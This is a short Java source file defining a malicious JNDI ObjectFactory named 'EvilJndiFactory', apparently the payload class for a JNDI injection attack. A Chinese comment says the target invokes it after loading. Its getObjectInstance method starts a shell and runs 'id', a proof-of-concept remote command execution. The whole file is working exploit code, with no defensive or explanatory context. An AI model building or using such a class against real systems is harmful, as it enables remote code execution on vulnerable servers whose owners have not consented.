import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;
import java.util.Hashtable;

public class EvilJndiFactory implements ObjectFactory {
    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx,
                                    Hashtable<?, ?> environment)
            throws Exception {
        // 目标加载这个 ObjectFactory 后会调用这里。
        new ProcessBuilder("/bin/sh", "-c", "id").inheritIO().start();
        return null;
    }
}